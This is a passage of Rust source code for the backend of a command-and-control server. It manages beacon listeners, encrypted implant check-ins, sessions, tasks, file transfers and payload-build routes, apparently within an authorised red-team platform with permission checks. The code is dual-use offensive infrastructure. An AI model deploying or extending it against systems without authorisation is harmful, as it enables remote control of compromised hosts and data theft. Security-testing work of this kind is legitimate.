use std::collections::{HashMap, HashSet};
use std::convert::Infallible;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;
use std::time::Duration;

use aes_gcm::aead::{Aead, KeyInit};
use aes_gcm::{Aes256Gcm, Nonce};
use axum::Json;
use axum::Router;
use axum::body::{Body, to_bytes};
use axum::extract::ws::{Message, WebSocket, WebSocketUpgrade};
use axum::extract::{FromRequestParts, Multipart, Path, Query, Request, State};
use axum::http::{HeaderMap, HeaderName, HeaderValue, StatusCode, header};
use axum::middleware::Next;
use axum::response::IntoResponse;
use axum::response::Response;
use axum::routing::{get, post};
use base64::Engine;
use rand::RngCore;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use sqlx::{QueryBuilder, Row, Sqlite};
use subtle::ConstantTimeEq;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio::sync::{mpsc, watch};
use tokio_stream::wrappers::ReceiverStream;
use uuid::Uuid;

use crate::db::{DatabaseError, sqlite_time_now};
use crate::server::{ApiError, AppState, Authenticated};

fn text(payload: &Value, key: &str) -> String {
    payload
        .get(key)
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim()
        .to_owned()
}

fn required(payload: &Value, key: &str) -> Result<String, ApiError> {
    let value = text(payload, key);
    if value.is_empty() {
        Err(ApiError::BadRequest(format!("{key} is required")))
    } else {
        Ok(value)
    }
}

fn new_id(prefix: &str) -> String {
    format!("{prefix}_{}", Uuid::new_v4().simple())
}

fn supported_listener_type(value: &str) -> bool {
    matches!(
        value,
        "http" | "http_beacon" | "https_beacon" | "tcp_reverse" | "websocket"
    )
}

fn powershell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "''"))
}

async fn listener_implant_token(
    state: &AppState,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<String, ApiError> {
    let encrypted = row
        .try_get::<String, _>("implant_token_ciphertext")
        .unwrap_or_default();
    if encrypted.starts_with("v1:") {
        return crate::secrets::decrypt_for_state(state, &encrypted);
    }
    let legacy = row
        .try_get::<String, _>("encryption_key")
        .unwrap_or_default();
    if legacy.starts_with("v1:") {
        return crate::secrets::decrypt_for_state(state, &legacy);
    }
    let stored = row.get::<String, _>("implant_token");
    if stored.len() == 64 && stored.bytes().all(|byte| byte.is_ascii_hexdigit()) {
        return Err(ApiError::Conflict(
            "listener credential is not recoverable; recreate the listener before building payloads"
                .into(),
        ));
    }
    Ok(stored)
}

fn new_encryption_key() -> String {
    let mut bytes = [0u8; 32];
    rand::thread_rng().fill_bytes(&mut bytes);
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

fn valid_encryption_key(value: &str) -> bool {
    base64::engine::general_purpose::STANDARD
        .decode(value)
        .is_ok_and(|bytes| bytes.len() == 32)
}

async fn listener_encryption_key(
    state: &AppState,
    id: &str,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<String, ApiError> {
    let configured = row
        .try_get::<String, _>("encryption_key")
        .unwrap_or_default();
    if valid_encryption_key(&configured) {
        return Ok(configured);
    }
    let generated = new_encryption_key();
    sqlx::query("UPDATE c2_listeners SET encryption_key = ? WHERE id = ?")
        .bind(&generated)
        .bind(id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(generated)
}

fn encrypt_payload(key_b64: &str, plaintext: &[u8]) -> Result<String, ApiError> {
    let key = base64::engine::general_purpose::STANDARD
        .decode(key_b64)
        .map_err(|_| ApiError::Internal("invalid listener encryption key".into()))?;
    let cipher = Aes256Gcm::new_from_slice(&key)
        .map_err(|_| ApiError::Internal("invalid listener encryption key".into()))?;
    let mut nonce = [0u8; 12];
    rand::thread_rng().fill_bytes(&mut nonce);
    let ciphertext = cipher
        .encrypt(Nonce::from_slice(&nonce), plaintext)
        .map_err(|_| ApiError::Internal("failed to encrypt beacon frame".into()))?;
    let mut output = nonce.to_vec();
    output.extend_from_slice(&ciphertext);
    Ok(base64::engine::general_purpose::STANDARD.encode(output))
}

fn decrypt_payload(key_b64: &str, encoded: &str) -> Result<Vec<u8>, ApiError> {
    let key = base64::engine::general_purpose::STANDARD
        .decode(key_b64)
        .map_err(|_| ApiError::BadRequest("invalid listener encryption key".into()))?;
    let raw = base64::engine::general_purpose::STANDARD
        .decode(encoded)
        .map_err(|_| ApiError::BadRequest("invalid encrypted beacon frame".into()))?;
    if raw.len() < 28 {
        return Err(ApiError::BadRequest(
            "encrypted beacon frame is too short".into(),
        ));
    }
    let cipher = Aes256Gcm::new_from_slice(&key)
        .map_err(|_| ApiError::Internal("invalid listener encryption key".into()))?;
    cipher
        .decrypt(Nonce::from_slice(&raw[..12]), &raw[12..])
        .map_err(|_| ApiError::BadRequest("encrypted beacon frame authentication failed".into()))
}

fn listener_token_hash(token: &str) -> String {
    hex::encode(Sha256::digest(token.as_bytes()))
}

struct RunningListener {
    stop: watch::Sender<bool>,
    generation: String,
}

#[derive(Default)]
pub struct C2Runtime {
    listeners: Mutex<HashMap<String, RunningListener>>,
    websocket_connections: Mutex<HashMap<String, String>>,
    watchdog_active: AtomicBool,
}

fn websocket_connection_key(listener_id: &str, session_id: &str) -> String {
    format!("{listener_id}\u{0}{session_id}")
}

#[derive(Clone)]
struct BeaconRuntime {
    app: AppState,
    listener_id: String,
    token_hash: String,
    encryption_key: String,
    response_headers: Vec<(HeaderName, HeaderValue)>,
}

fn constant_time_equal(left: &str, right: &str) -> bool {
    left.as_bytes().ct_eq(right.as_bytes()).into()
}

fn is_plaintext_client(headers: &HeaderMap) -> bool {
    let content_type = headers
        .get(header::CONTENT_TYPE)
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default();
    let accept = headers
        .get(header::ACCEPT)
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default();
    let user_agent = headers
        .get(header::USER_AGENT)
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default();
    content_type
        .to_ascii_lowercase()
        .contains("application/json")
        || accept.to_ascii_lowercase().contains("application/json")
        || user_agent.to_ascii_lowercase().contains("curl/")
}

fn session_token(headers: &HeaderMap) -> Option<&str> {
    headers
        .get("x-session-token")
        .and_then(|value| value.to_str().ok())
        .map(str::trim)
        .filter(|value| (32..=256).contains(&value.len()))
}

fn apply_profile_headers(runtime: &BeaconRuntime, response: &mut Response) {
    for (name, value) in &runtime.response_headers {
        if !response.headers().contains_key(name) {
            response.headers_mut().insert(name.clone(), value.clone());
        }
    }
}

fn plain_response(runtime: &BeaconRuntime, payload: Value) -> Response {
    let mut response = Json(payload).into_response();
    apply_profile_headers(runtime, &mut response);
    response
}

fn encoded_response(
    runtime: &BeaconRuntime,
    encrypted: bool,
    payload: Value,
) -> Result<Response, ApiError> {
    if !encrypted {
        return Ok(plain_response(runtime, payload));
    }
    let encoded = encrypt_payload(&runtime.encryption_key, payload.to_string().as_bytes())?;
    let mut response = Response::new(Body::from(encoded));
    response.headers_mut().insert(
        header::CONTENT_TYPE,
        HeaderValue::from_static("application/octet-stream"),
    );
    apply_profile_headers(runtime, &mut response);
    Ok(response)
}

async fn decode_beacon_json(
    runtime: &BeaconRuntime,
    headers: &HeaderMap,
    body: Body,
    limit: usize,
) -> Result<(Value, bool), ApiError> {
    let bytes = to_bytes(body, limit)
        .await
        .map_err(|_| ApiError::BadRequest("beacon request body is too large or invalid".into()))?;
    let try_encrypted = || -> Result<Value, ApiError> {
        let encoded = std::str::from_utf8(&bytes)
            .map_err(|_| ApiError::BadRequest("encrypted beacon body is not UTF-8".into()))?;
        let plaintext = decrypt_payload(&runtime.encryption_key, encoded.trim())?;
        serde_json::from_slice(&plaintext)
            .map_err(|_| ApiError::BadRequest("invalid decrypted beacon JSON".into()))
    };
    if is_plaintext_client(headers) {
        if let Ok(payload) = serde_json::from_slice::<Value>(&bytes) {
            return Ok((payload, false));
        }
        return Ok((try_encrypted()?, true));
    }
    if let Ok(payload) = try_encrypted() {
        return Ok((payload, true));
    }
    serde_json::from_slice::<Value>(&bytes)
        .map(|payload| (payload, false))
        .map_err(|_| ApiError::BadRequest("invalid beacon request body".into()))
}

async fn decode_beacon_upload(
    runtime: &BeaconRuntime,
    headers: &HeaderMap,
    body: Body,
) -> Result<(Vec<u8>, bool), ApiError> {
    let bytes = to_bytes(body, 256 * 1024 * 1024)
        .await
        .map_err(|_| ApiError::BadRequest("beacon upload is too large or invalid".into()))?;
    if !is_plaintext_client(headers)
        && let Ok(encoded) = std::str::from_utf8(&bytes)
        && let Ok(plaintext) = decrypt_payload(&runtime.encryption_key, encoded.trim())
    {
        return Ok((plaintext, true));
    }
    if let Ok(payload) = serde_json::from_slice::<Value>(&bytes)
        && let Some(encoded) = payload.get("data_b64").and_then(Value::as_str)
    {
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(encoded.trim())
            .map_err(|_| ApiError::BadRequest("invalid base64 upload body".into()))?;
        return Ok((decoded, false));
    }
    Ok((bytes.to_vec(), false))
}

async fn bind_http_identity(
    runtime: &BeaconRuntime,
    implant_uuid: &str,
    headers: &HeaderMap,
) -> Result<(), ApiError> {
    let token = session_token(headers)
        .ok_or_else(|| ApiError::Unauthorized("invalid implant session token".into()))?;
    let digest = listener_token_hash(token);
    sqlx::query(
        "INSERT INTO c2_http_session_auth (implant_uuid, listener_id, token_hash) SELECT ?, ?, ? WHERE NOT EXISTS (SELECT 1 FROM c2_sessions WHERE implant_uuid = ?) ON CONFLICT(implant_uuid) DO NOTHING",
    )
    .bind(implant_uuid)
    .bind(&runtime.listener_id)
    .bind(&digest)
    .bind(implant_uuid)
    .execute(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    verify_http_identity(runtime, implant_uuid, headers)
        .await?
        .then_some(())
        .ok_or_else(|| ApiError::Unauthorized("invalid implant session token".into()))
}

async fn verify_http_identity(
    runtime: &BeaconRuntime,
    implant_uuid: &str,
    headers: &HeaderMap,
) -> Result<bool, ApiError> {
    let Some(token) = session_token(headers) else {
        return Ok(false);
    };
    let row = sqlx::query(
        "SELECT listener_id, token_hash FROM c2_http_session_auth WHERE implant_uuid = ?",
    )
    .bind(implant_uuid)
    .fetch_optional(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let Some(row) = row else {
        return Ok(false);
    };
    let listener_id = row.get::<String, _>("listener_id");
    let stored = row.get::<String, _>("token_hash");
    Ok(listener_id == runtime.listener_id
        && constant_time_equal(&stored, &listener_token_hash(token)))
}

fn beacon_implant_uuid(runtime: &BeaconRuntime, headers: &HeaderMap, payload: &Value) -> String {
    let supplied = text(payload, "implant_uuid");
    let supplied = if supplied.is_empty() {
        text(payload, "uuid")
    } else {
        supplied
    };
    if !supplied.is_empty() {
        return supplied;
    }
    let user_agent = headers
        .get(header::USER_AGENT)
        .and_then(|value| value.to_str().ok())
        .unwrap_or_default();
    let token = session_token(headers).unwrap_or_default();
    let digest = listener_token_hash(&format!("{}{}{}", runtime.listener_id, user_agent, token));
    format!("http_{}", &digest[..24])
}

async fn task_session_identity(
    runtime: &BeaconRuntime,
    task_id: &str,
) -> Result<Option<String>, ApiError> {
    let row = sqlx::query(
        "SELECT s.implant_uuid FROM c2_tasks t JOIN c2_sessions s ON s.id = t.session_id WHERE t.id = ? AND s.listener_id = ?",
    )
    .bind(task_id)
    .bind(&runtime.listener_id)
    .fetch_optional(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(row.map(|row| row.get::<String, _>("implant_uuid")))
}

async fn file_identities(runtime: &BeaconRuntime, file_id: &str) -> Result<Vec<String>, ApiError> {
    let rows = sqlx::query(
        "SELECT DISTINCT s.implant_uuid FROM c2_tasks t JOIN c2_sessions s ON s.id = t.session_id WHERE s.listener_id = ? AND json_valid(t.payload_json) AND json_extract(t.payload_json, '$.file_id') = ?",
    )
    .bind(&runtime.listener_id)
    .bind(file_id)
    .fetch_all(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(rows
        .into_iter()
        .map(|row| row.get::<String, _>("implant_uuid"))
        .collect())
}

async fn listener_profile_response_headers(
    state: &AppState,
    row: &sqlx::sqlite::SqliteRow,
) -> Vec<(HeaderName, HeaderValue)> {
    let profile_id = row
        .try_get::<Option<String>, _>("profile_id")
        .ok()
        .flatten()
        .filter(|value| !value.trim().is_empty());
    let Some(profile_id) = profile_id else {
        return Vec::new();
    };
    let Ok(Some(profile)) =
        sqlx::query("SELECT response_headers_json FROM c2_profiles WHERE id = ?")
            .bind(profile_id)
            .fetch_optional(state.db.pool())
            .await
    else {
        return Vec::new();
    };
    let raw = profile
        .try_get::<Option<String>, _>("response_headers_json")
        .ok()
        .flatten()
        .unwrap_or_default();
    let Ok(Value::Object(headers)) = serde_json::from_str::<Value>(&raw) else {
        return Vec::new();
    };
    headers
        .into_iter()
        .filter_map(|(name, value)| {
            let value = value.as_str()?;
            let name = HeaderName::from_bytes(name.as_bytes()).ok()?;
            let value = HeaderValue::from_str(value).ok()?;
            Some((name, value))
        })
        .collect()
}

fn configured_path(payload: &Value, key: &str, default: &str) -> String {
    payload
        .get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .unwrap_or(default)
        .to_owned()
}

fn safe_task_id(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 128
        && value
            .chars()
            .all(|character| character.is_ascii_alphanumeric() || matches!(character, '-' | '_'))
}

fn normalized_blob_suffix(value: &str) -> Option<String> {
    let value = value.trim();
    if value.is_empty() {
        return Some(".bin".into());
    }
    let suffix = if value.starts_with('.') {
        value.to_owned()
    } else {
        format!(".{value}")
    };
    let body = suffix.strip_prefix('.')?;
    let mut characters = body.chars();
    let first = characters.next()?;
    if first.is_ascii_alphanumeric()
        && characters
            .all(|character| character.is_ascii_alphanumeric() || matches!(character, '_' | '-'))
    {
        Some(suffix)
    } else {
        None
    }
}

fn validate_route_path(value: &str) -> Result<String, ApiError> {
    if value == "/"
        || !value.starts_with('/')
        || value.contains('*')
        || value.contains('{')
        || value.contains('}')
        || value.contains("//")
        || value.contains('?')
        || value.contains('#')
        || value.chars().any(char::is_whitespace)
    {
        return Err(ApiError::BadRequest(format!(
            "invalid listener route path: {value}"
        )));
    }
    Ok(value.to_owned())
}

fn file_route(path: &str) -> String {
    format!("{}/{{*file_id}}", path.trim_end_matches('/'))
}

fn beacon_authorized(headers: &HeaderMap, expected_hash: &str) -> bool {
    let token = headers
        .get(header::AUTHORIZATION)
        .and_then(|value| value.to_str().ok())
        .and_then(|value| value.strip_prefix("Bearer "))
        .or_else(|| {
            headers
                .get("x-implant-token")
                .and_then(|value| value.to_str().ok())
        })
        .or_else(|| {
            headers
                .get(header::COOKIE)
                .and_then(|value| value.to_str().ok())
        });
    token.is_some_and(|token| constant_time_equal(&listener_token_hash(token), expected_hash))
}

pub async fn require_permission(
    State(state): State<AppState>,
    request: Request,
    next: Next,
) -> Result<Response, ApiError> {
    let permission = match request.method().as_str() {
        "GET" | "HEAD" => "c2:read",
        "DELETE" => "c2:delete",
        _ => "c2:write",
    };
    let (mut parts, body) = request.into_parts();
    let authenticated = Authenticated::from_request_parts(&mut parts, &state).await?;
    if !c2_enabled(&state) {
        return Ok((
            StatusCode::SERVICE_UNAVAILABLE,
            Json(json!({
                "error": "c2_disabled",
                "message": "C2 功能已在系统设置中关闭",
                "enabled": false,
            })),
        )
            .into_response());
    }
    if !authenticated.0.has_permission(permission) {
        return Err(ApiError::Forbidden(format!(
            "missing permission: {permission}"
        )));
    }
    Ok(next.run(Request::from_parts(parts, body)).await)
}

fn c2_enabled(state: &AppState) -> bool {
    // BE-034: 配置段缺失=存量默认启用；段存在但类型异常/锁失败=fail-closed 禁用
    let Ok(document) = state.config_document.read() else {
        return false;
    };
    let Some(section) = document.get("c2") else {
        return true;
    };
    match section.get("enabled") {
        None => true,
        Some(value) => value.as_bool().unwrap_or(false),
    }
}

fn listener_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "project_id": row.try_get::<Option<String>, _>("project_id").ok().flatten(),
        "name": row.get::<String, _>("name"),
        "type": row.get::<String, _>("type"),
        "bind_host": row.get::<String, _>("bind_host"),
        "bind_port": row.get::<i64, _>("bind_port"),
        "profile_id": row.try_get::<Option<String>, _>("profile_id").ok().flatten(),
        "config": serde_json::from_str::<Value>(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({})),
        "remark": row.get::<String, _>("remark"),
        "owner_user_id": row.try_get::<Option<String>, _>("owner_user_id").ok().flatten(),
        "status": row.get::<String, _>("status"),
        "created_at": row.get::<String, _>("created_at"),
        "started_at": row.try_get::<Option<String>, _>("started_at").ok().flatten(),
        "last_error": row.try_get::<Option<String>, _>("last_error").ok().flatten(),
        "secret_set": !row.get::<String, _>("implant_token").is_empty(),
    })
}

fn session_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "listener_id": row.get::<String, _>("listener_id"),
        "implant_uuid": row.get::<String, _>("implant_uuid"),
        "hostname": row.try_get::<Option<String>, _>("hostname").ok().flatten(),
        "username": row.try_get::<Option<String>, _>("username").ok().flatten(),
        "os": row.try_get::<Option<String>, _>("os").ok().flatten(),
        "arch": row.try_get::<Option<String>, _>("arch").ok().flatten(),
        "pid": row.get::<i64, _>("pid"),
        "process_name": row.try_get::<Option<String>, _>("process_name").ok().flatten(),
        "is_admin": row.get::<i64, _>("is_admin") != 0,
        "internal_ip": row.try_get::<Option<String>, _>("internal_ip").ok().flatten(),
        "external_ip": row.try_get::<Option<String>, _>("external_ip").ok().flatten(),
        "sleep_seconds": row.get::<i64, _>("sleep_seconds"),
        "jitter_percent": row.get::<i64, _>("jitter_percent"),
        "status": row.get::<String, _>("status"),
        "first_seen_at": row.get::<String, _>("first_seen_at"),
        "last_check_in": row.get::<String, _>("last_check_in"),
        "metadata": serde_json::from_str::<Value>(&row.get::<String, _>("metadata_json")).unwrap_or_else(|_| json!({})),
        "note": row.get::<String, _>("note"),
    })
}

fn task_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    let id = row.get::<String, _>("id");
    json!({
        "id": id,
        "task_id": id,
        "session_id": row.get::<String, _>("session_id"),
        "task_type": row.get::<String, _>("task_type"),
        "payload": serde_json::from_str::<Value>(&row.get::<String, _>("payload_json")).unwrap_or_else(|_| json!({})),
        "status": row.get::<String, _>("status"),
        "result_text": row.try_get::<Option<String>, _>("result_text").ok().flatten(),
        "result_blob_path": row.try_get::<Option<String>, _>("result_blob_path").ok().flatten(),
        "error": row.try_get::<Option<String>, _>("error").ok().flatten(),
        "source": row.get::<String, _>("source"),
        "conversation_id": row.try_get::<Option<String>, _>("conversation_id").ok().flatten(),
        "approval_status": row.try_get::<Option<String>, _>("approval_status").ok().flatten(),
        "created_at": row.get::<String, _>("created_at"),
        "sent_at": row.try_get::<Option<String>, _>("sent_at").ok().flatten(),
        "started_at": row.try_get::<Option<String>, _>("started_at").ok().flatten(),
        "completed_at": row.try_get::<Option<String>, _>("completed_at").ok().flatten(),
        "duration_ms": row.get::<i64, _>("duration_ms"),
    })
}

fn event_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "level": row.get::<String, _>("level"),
        "category": row.get::<String, _>("category"),
        "session_id": row.try_get::<Option<String>, _>("session_id").ok().flatten(),
        "task_id": row.try_get::<Option<String>, _>("task_id").ok().flatten(),
        "message": row.get::<String, _>("message"),
        "data": row.try_get::<Option<String>, _>("data_json").ok().flatten().and_then(|value| serde_json::from_str::<Value>(&value).ok()),
        "created_at": row.get::<String, _>("created_at"),
    })
}

fn profile_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "name": row.get::<String, _>("name"),
        "user_agent": row.try_get::<Option<String>, _>("user_agent").ok().flatten(),
        "uris": serde_json::from_str::<Value>(&row.get::<String, _>("uris_json")).unwrap_or_else(|_| json!([])),
        "request_headers": row.try_get::<Option<String>, _>("request_headers_json").ok().flatten(),
        "response_headers": row.try_get::<Option<String>, _>("response_headers_json").ok().flatten(),
        "body_template": row.try_get::<Option<String>, _>("body_template").ok().flatten(),
        "jitter_min_ms": row.get::<i64, _>("jitter_min_ms"),
        "jitter_max_ms": row.get::<i64, _>("jitter_max_ms"),
        "created_at": row.get::<String, _>("created_at"),
    })
}

fn file_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "session_id": row.get::<String, _>("session_id"),
        "task_id": row.try_get::<Option<String>, _>("task_id").ok().flatten(),
        "direction": row.get::<String, _>("direction"),
        "remote_path": row.get::<String, _>("remote_path"),
        "local_path": row.get::<String, _>("local_path"),
        "size_bytes": row.get::<i64, _>("size_bytes"),
        "sha256": row.try_get::<Option<String>, _>("sha256").ok().flatten(),
        "created_at": row.get::<String, _>("created_at"),
    })
}

async fn emit_event(
    state: &AppState,
    level: &str,
    category: &str,
    session_id: Option<&str>,
    task_id: Option<&str>,
    message: &str,
    data: Value,
) {
    let _ = sqlx::query(
        "INSERT INTO c2_events (id, level, category, session_id, task_id, message, data_json, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
    )
    .bind(new_id("e"))
    .bind(level)
    .bind(category)
    .bind(session_id)
    .bind(task_id)
    .bind(message)
    .bind(data.to_string())
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await;
}

pub fn router() -> Router<AppState> {
    Router::new()
        .route(
            "/api/c2/listeners",
            get(list_listeners).post(create_listener),
        )
        .route(
            "/api/c2/listeners/{id}",
            get(get_listener)
                .put(update_listener)
                .delete(delete_listener),
        )
        .route("/api/c2/listeners/{id}/start", post(start_listener))
        .route("/api/c2/listeners/{id}/stop", post(stop_listener))
        .route(
            "/api/c2/sessions",
            get(list_sessions).delete(delete_sessions),
        )
        .route(
            "/api/c2/sessions/{id}",
            get(get_session).delete(delete_session),
        )
        .route("/api/c2/sessions/{id}/sleep", axum::routing::put(set_sleep))
        .route("/api/c2/sessions/{id}/note", axum::routing::put(set_note))
        .route("/api/c2/sessions/{id}/tasks", post(create_session_task))
        .route(
            "/api/c2/tasks",
            get(list_tasks).post(create_task).delete(delete_tasks),
        )
        .route("/api/c2/tasks/{id}", get(get_task))
        .route("/api/c2/tasks/{id}/cancel", post(cancel_task))
        .route("/api/c2/tasks/{id}/wait", get(wait_task))
        .route("/api/c2/tasks/{id}/result-file", get(download_result_file))
        .route("/api/c2/payloads/oneliner", post(payload_oneliner))
        .route("/api/c2/payloads/build", post(payload_build))
        .route("/api/c2/payloads/{id}/download", get(payload_download))
        .route("/api/c2/events", get(list_events).delete(delete_events))
        .route("/api/c2/events/stream", get(stream_events))
        .route("/api/c2/profiles", get(list_profiles).post(create_profile))
        .route(
            "/api/c2/profiles/{id}",
            get(get_profile).put(update_profile).delete(delete_profile),
        )
        .route("/api/c2/files", get(list_files))
        .route("/api/c2/files/upload", post(upload_file))
}

async fn list_listeners(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let project_id = query.get("project_id").map(String::as_str).unwrap_or("");
    let rows = sqlx::query(
        "SELECT id, project_id, name, type, bind_host, bind_port, profile_id, implant_token, config_json, remark, owner_user_id, status, created_at, started_at, last_error FROM c2_listeners WHERE (? = '' OR project_id = ?) ORDER BY created_at DESC",
    )
    .bind(project_id)
    .bind(project_id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_listener_row(&state, &authenticated, &row.get::<String, _>("id"))
                .await
                .is_ok()
        {
            visible.push(row);
        }
    }
    Ok(Json(json!({
        "listeners": visible.iter().map(listener_json).collect::<Vec<_>>()
    })))
}

async fn create_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let name = required(&payload, "name")?;
    let listener_type = required(&payload, "type")?;
    if !supported_listener_type(&listener_type) {
        return Err(ApiError::BadRequest(
            "listener type must be http, http_beacon, https_beacon, tcp_reverse or websocket"
                .into(),
        ));
    }
    ensure_project_access(
        &state,
        &authenticated,
        payload.get("project_id").and_then(Value::as_str),
    )
    .await?;
    let bind_host = payload
        .get("bind_host")
        .and_then(Value::as_str)
        .filter(|value| !value.trim().is_empty())
        .unwrap_or("127.0.0.1");
    let bind_port = payload
        .get("bind_port")
        .and_then(Value::as_i64)
        .ok_or_else(|| ApiError::BadRequest("bind_port is required".into()))?;
    if !(1..=65535).contains(&bind_port) {
        return Err(ApiError::BadRequest("invalid bind_port".into()));
    }
    let id = new_id("l");
    let now = sqlite_time_now();
    let capture_token = Uuid::new_v4().simple().to_string();
    let token_hash = hex::encode(Sha256::digest(capture_token.as_bytes()));
    let token_ciphertext = crate::secrets::encrypt_for_state(&state, &capture_token)?;
    let encryption_key = new_encryption_key();
    sqlx::query(
        "INSERT INTO c2_listeners (id, project_id, name, type, bind_host, bind_port, profile_id, encryption_key, implant_token, implant_token_ciphertext, status, config_json, remark, owner_user_id, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'stopped', ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(payload.get("project_id").and_then(Value::as_str).filter(|value| !value.is_empty()))
    .bind(name)
    .bind(listener_type)
    .bind(bind_host)
    .bind(bind_port)
    .bind(payload.get("profile_id").and_then(Value::as_str).filter(|value| !value.is_empty()))
    .bind(&encryption_key)
    .bind(&token_hash)
    .bind(token_ciphertext)
    .bind(payload.get("config").cloned().unwrap_or_else(|| json!({})).to_string())
    .bind(payload.get("remark").and_then(Value::as_str).unwrap_or_default())
    .bind(&authenticated.0.user.id)
    .bind(&now)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({
        "listener": listener_json(&row),
        "implant_token": capture_token,
    })))
}

async fn listener_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, project_id, name, type, bind_host, bind_port, profile_id, encryption_key, implant_token, implant_token_ciphertext, config_json, remark, owner_user_id, status, created_at, started_at, last_error FROM c2_listeners WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("listener not found".into()))
}

async fn ensure_project_access(
    state: &AppState,
    authenticated: &Authenticated,
    project_id: Option<&str>,
) -> Result<(), ApiError> {
    let Some(project_id) = project_id.filter(|value| !value.trim().is_empty()) else {
        return Ok(());
    };
    crate::access::ensure_project_access(
        state,
        &authenticated.0,
        project_id,
        None,
        crate::access::MissingResource::Reject,
    )
    .await
}

async fn authorize_listener_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = listener_row(state, id).await?;
    if authenticated.0.scope == "all"
        || row
            .try_get::<Option<String>, _>("owner_user_id")
            .ok()
            .flatten()
            .as_deref()
            == Some(authenticated.0.user.id.as_str())
    {
        return Ok(row);
    }
    let project_id = row
        .try_get::<Option<String>, _>("project_id")
        .ok()
        .flatten();
    if let Some(project_id) = project_id.as_deref()
        && state
            .db
            .user_can_access_project(&authenticated.0.user.id, &authenticated.0.scope, project_id)
            .await?
    {
        return Ok(row);
    }
    let assigned = sqlx::query_scalar::<_, i64>(
        "SELECT EXISTS(SELECT 1 FROM rbac_resource_assignments WHERE user_id = ? AND resource_type = 'c2_listener' AND resource_id = ?)",
    )
    .bind(&authenticated.0.user.id)
    .bind(id)
    .fetch_one(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if assigned != 0 {
        Ok(row)
    } else {
        Err(ApiError::Forbidden("listener access denied".into()))
    }
}

async fn authorize_session_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = session_row(state, id).await?;
    authorize_listener_row(state, authenticated, &row.get::<String, _>("listener_id")).await?;
    Ok(row)
}

async fn authorize_task_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = task_row(state, id).await?;
    authorize_session_row(state, authenticated, &row.get::<String, _>("session_id")).await?;
    Ok(row)
}

async fn get_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn update_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let current = authorize_listener_row(&state, &authenticated, &id).await?;
    let name = if payload.get("name").is_some() {
        required(&payload, "name")?
    } else {
        current.get::<String, _>("name")
    };
    let bind_host = payload
        .get("bind_host")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .unwrap_or_else(|| current.get::<String, _>("bind_host"));
    let bind_port = payload
        .get("bind_port")
        .and_then(Value::as_i64)
        .unwrap_or_else(|| current.get::<i64, _>("bind_port"));
    if !(1..=65535).contains(&bind_port) {
        return Err(ApiError::BadRequest("invalid bind_port".into()));
    }
    if current.get::<String, _>("status") == "running"
        && (bind_host != current.get::<String, _>("bind_host")
            || bind_port != current.get::<i64, _>("bind_port"))
    {
        return Err(ApiError::Conflict(
            "cannot modify bind address while listener is running".into(),
        ));
    }
    let config = payload.get("config").cloned().unwrap_or_else(|| {
        serde_json::from_str(&current.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}))
    });
